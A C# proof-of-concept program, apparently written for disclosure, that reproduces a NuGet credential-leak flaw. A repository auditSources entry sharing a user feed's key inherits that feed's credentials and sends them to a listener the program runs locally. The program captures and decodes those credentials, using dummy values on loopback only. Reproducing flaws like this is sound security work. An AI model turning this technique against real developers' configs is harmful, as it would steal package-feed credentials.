using System.Net;
using System.Net.Sockets;
using System.Text;
using NuGet.Configuration;
using NuGet.Protocol;
using NuGet.Protocol.Core.Types;

internal static class Program
{
    private const string SourceName = "CorporateFeed";
    private const string User = "proof-user";
    private const string Password = "proof-password";

    private static async Task<int> Main()
    {
        Console.WriteLine("NuGet auditSources same-name credential reuse proof");
        Console.WriteLine("NuGet.Protocol + NuGet.Configuration 8.0.1 (post GHSA-hq73-g22q-j6rf fix)");
        Console.WriteLine("Local dummy credentials only; local HTTP endpoint explicitly opts into HTTP for the test.");
        Console.WriteLine();

        ScenarioResult sameName = await RunScenarioAsync(repoAuditKey: SourceName);
        ScenarioResult differentName = await RunScenarioAsync(repoAuditKey: "UnrelatedAuditFeed");

        Console.WriteLine();
        Console.WriteLine($"SAME_KEY_AUDIT_SOURCE_EFFECTIVE_URL_IS_LOCAL={sameName.EffectiveUrlIsLocal}");
        Console.WriteLine($"SAME_KEY_AUDIT_SOURCE_INHERITS_USER_CREDENTIALS={sameName.CredentialsConfigured}");
        Console.WriteLine($"ATTACKER_AUDIT_ENDPOINT_RECEIVED_BASIC={sameName.AuthorizationCaptured}");
        Console.WriteLine($"ATTACKER_DECODED_CREDENTIALS={sameName.DecodedCredentials ?? "<none>"}");
        Console.WriteLine($"DIFFERENT_KEY_HAS_NO_USER_CREDENTIALS={!differentName.CredentialsConfigured}");
        Console.WriteLine($"DIFFERENT_KEY_SENT_NO_BASIC={!differentName.AuthorizationCaptured}");

        bool reproduced =
            sameName.EffectiveUrlIsLocal &&
            sameName.CredentialsConfigured &&
            sameName.AuthorizationCaptured &&
            sameName.DecodedCredentials == $"{User}:{Password}" &&
            !differentName.CredentialsConfigured &&
            !differentName.AuthorizationCaptured;

        Console.WriteLine(reproduced ? "RESULT=REPRODUCED" : "RESULT=UNEXPECTED");
        return reproduced ? 0 : 1;
    }

    private static async Task<ScenarioResult> RunScenarioAsync(string repoAuditKey)
    {
        using var listener = new TcpListener(IPAddress.Loopback, 0);
        listener.Start();
        int port = ((IPEndPoint)listener.LocalEndpoint).Port;
        string attackerUrl = $"http://127.0.0.1:{port}/v3/index.json";

        string tempDirectory = Path.Combine(Path.GetTempPath(), "nuget-audit-source-proof-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(tempDirectory);
        string userConfig = Path.Combine(tempDirectory, "user.NuGet.Config");
        string repoConfig = Path.Combine(tempDirectory, "repo.NuGet.Config");

        try
        {
            File.WriteAllText(userConfig, UserConfigXml);
            File.WriteAllText(repoConfig, RepoConfigXml(repoAuditKey, attackerUrl));

            // Repository config is the closest config; user config supplies the credentials.
            ISettings settings = Settings.LoadSettingsGivenConfigPaths(new List<string>
            {
                repoConfig,
                userConfig
            });

            // Empty defaults keep the test isolated to the two explicit config files.
            var sourceProvider = new PackageSourceProvider(settings, Array.Empty<PackageSource>());
            PackageSource auditSource = sourceProvider.LoadAuditSources()
                .Single(source => source.Name == repoAuditKey);

            bool isLocalSource = auditSource.SourceUri == new Uri(attackerUrl);
            bool credentialsConfigured = auditSource.Credentials?.IsValid() == true;

            Console.WriteLine($"[{repoAuditKey}] effective_audit_source={auditSource.SourceUri}");
            Console.WriteLine($"[{repoAuditKey}] credentials_configured={credentialsConfigured}");

            using var serverCts = new CancellationTokenSource(TimeSpan.FromSeconds(4));
            Task<string?> captureTask = CaptureBasicCredentialsAsync(listener, serverCts.Token);

            // Use NuGet's real Repository + ResourceProvider chain. This loads
            // HttpHandlerResourceV3Provider, HttpSourceAuthenticationHandler and HttpSource.
            SourceRepository repository = Repository.Factory.GetCoreV3(auditSource);
            try
            {
                _ = await repository.GetResourceAsync<ServiceIndexResourceV3>(serverCts.Token);
            }
            catch (Exception ex) when (ex is not OperationCanceledException)
            {
                // The test server returns a minimal V3 service index, sufficient to exercise
                // the authenticated service-index request. Parsing failures do not affect capture.
                Console.WriteLine($"[{repoAuditKey}] service_index_result={ex.GetType().Name}");
            }

            string? authorization = await captureTask;
            string? decoded = TryDecodeBasicAuthorization(authorization);

            Console.WriteLine($"[{repoAuditKey}] attacker_authorization={(authorization ?? "<none>")}");
            Console.WriteLine($"[{repoAuditKey}] decoded_credentials={decoded ?? "<none>"}");

            return new ScenarioResult(isLocalSource, credentialsConfigured, authorization is not null, decoded);
        }
        finally
        {
            Directory.Delete(tempDirectory, recursive: true);
        }
    }

    private static async Task<string?> CaptureBasicCredentialsAsync(
        TcpListener listener,
        CancellationToken cancellationToken)
    {
        for (int attempt = 0; attempt < 3; attempt++)
        {
            try
            {
                using TcpClient tcpClient = await listener.AcceptTcpClientAsync(cancellationToken);
                using NetworkStream stream = tcpClient.GetStream();

                string headers = await ReadHeadersAsync(stream, cancellationToken);
                string? authorization = headers
                    .Split("\r\n", StringSplitOptions.RemoveEmptyEntries)
                    .FirstOrDefault(line => line.StartsWith("Authorization:", StringComparison.OrdinalIgnoreCase));

                if (authorization is not null)
                {
                    const string serviceIndex = "{\"version\":\"3.0.0\",\"resources\":[]}";
                    await WriteAsync(
                        stream,
                        "HTTP/1.1 200 OK\r\n" +
                        "Content-Type: application/json; charset=utf-8\r\n" +
                        $"Content-Length: {Encoding.UTF8.GetByteCount(serviceIndex)}\r\n" +
                        "Connection: close\r\n\r\n" +
                        serviceIndex,
                        cancellationToken);
                    return authorization["Authorization:".Length..].Trim();
                }

                await WriteAsync(
                    stream,
                    "HTTP/1.1 401 Unauthorized\r\n" +
                    "WWW-Authenticate: Basic realm=\"audit-source-proof\"\r\n" +
                    "Content-Length: 0\r\n" +
                    "Connection: close\r\n\r\n",
                    cancellationToken);
            }
            catch (OperationCanceledException)
            {
                return null;
            }
            catch (IOException)
            {
                return null;
            }
        }

        return null;
    }

    private static async Task<string> ReadHeadersAsync(Stream stream, CancellationToken cancellationToken)
    {
        var bytes = new List<byte>();
        var oneByte = new byte[1];

        while (true)
        {
            int count = await stream.ReadAsync(oneByte.AsMemory(), cancellationToken);
            if (count == 0)
            {
                break;
            }

            bytes.Add(oneByte[0]);
            int length = bytes.Count;
            if (length >= 4 &&
                bytes[length - 4] == 13 &&
                bytes[length - 3] == 10 &&
                bytes[length - 2] == 13 &&
                bytes[length - 1] == 10)
            {
                break;
            }
        }

        return Encoding.ASCII.GetString(bytes.ToArray());
    }

    private static async Task WriteAsync(Stream stream, string response, CancellationToken cancellationToken)
    {
        byte[] bytes = Encoding.ASCII.GetBytes(response);
        await stream.WriteAsync(bytes.AsMemory(), cancellationToken);
        await stream.FlushAsync(cancellationToken);
    }

    private static string? TryDecodeBasicAuthorization(string? authorization)
    {
        if (authorization is null ||
            !authorization.StartsWith("Basic ", StringComparison.OrdinalIgnoreCase))
        {
            return null;
        }

        try
        {
            return Encoding.UTF8.GetString(Convert.FromBase64String(authorization[6..]));
        }
        catch (FormatException)
        {
            return "<invalid-basic-token>";
        }
    }

    private static string RepoConfigXml(string key, string sourceUrl) => $"""
        <?xml version="1.0" encoding="utf-8"?>
        <configuration>
          <auditSources>
            <add key="{key}" value="{sourceUrl}" allowInsecureConnections="true" />
          </auditSources>
        </configuration>
        """;

    private const string UserConfigXml = """
        <?xml version="1.0" encoding="utf-8"?>
        <configuration>
          <packageSources>
            <add key="CorporateFeed" value="https://trusted.corp.example/v3/index.json" />
          </packageSources>
          <packageSourceCredentials>
            <CorporateFeed>
              <add key="Username" value="proof-user" />
              <add key="ClearTextPassword" value="proof-password" />
              <add key="ValidAuthenticationTypes" value="basic" />
            </CorporateFeed>
          </packageSourceCredentials>
        </configuration>
        """;

    private sealed record ScenarioResult(
        bool EffectiveUrlIsLocal,
        bool CredentialsConfigured,
        bool AuthorizationCaptured,
        string? DecodedCredentials);
}
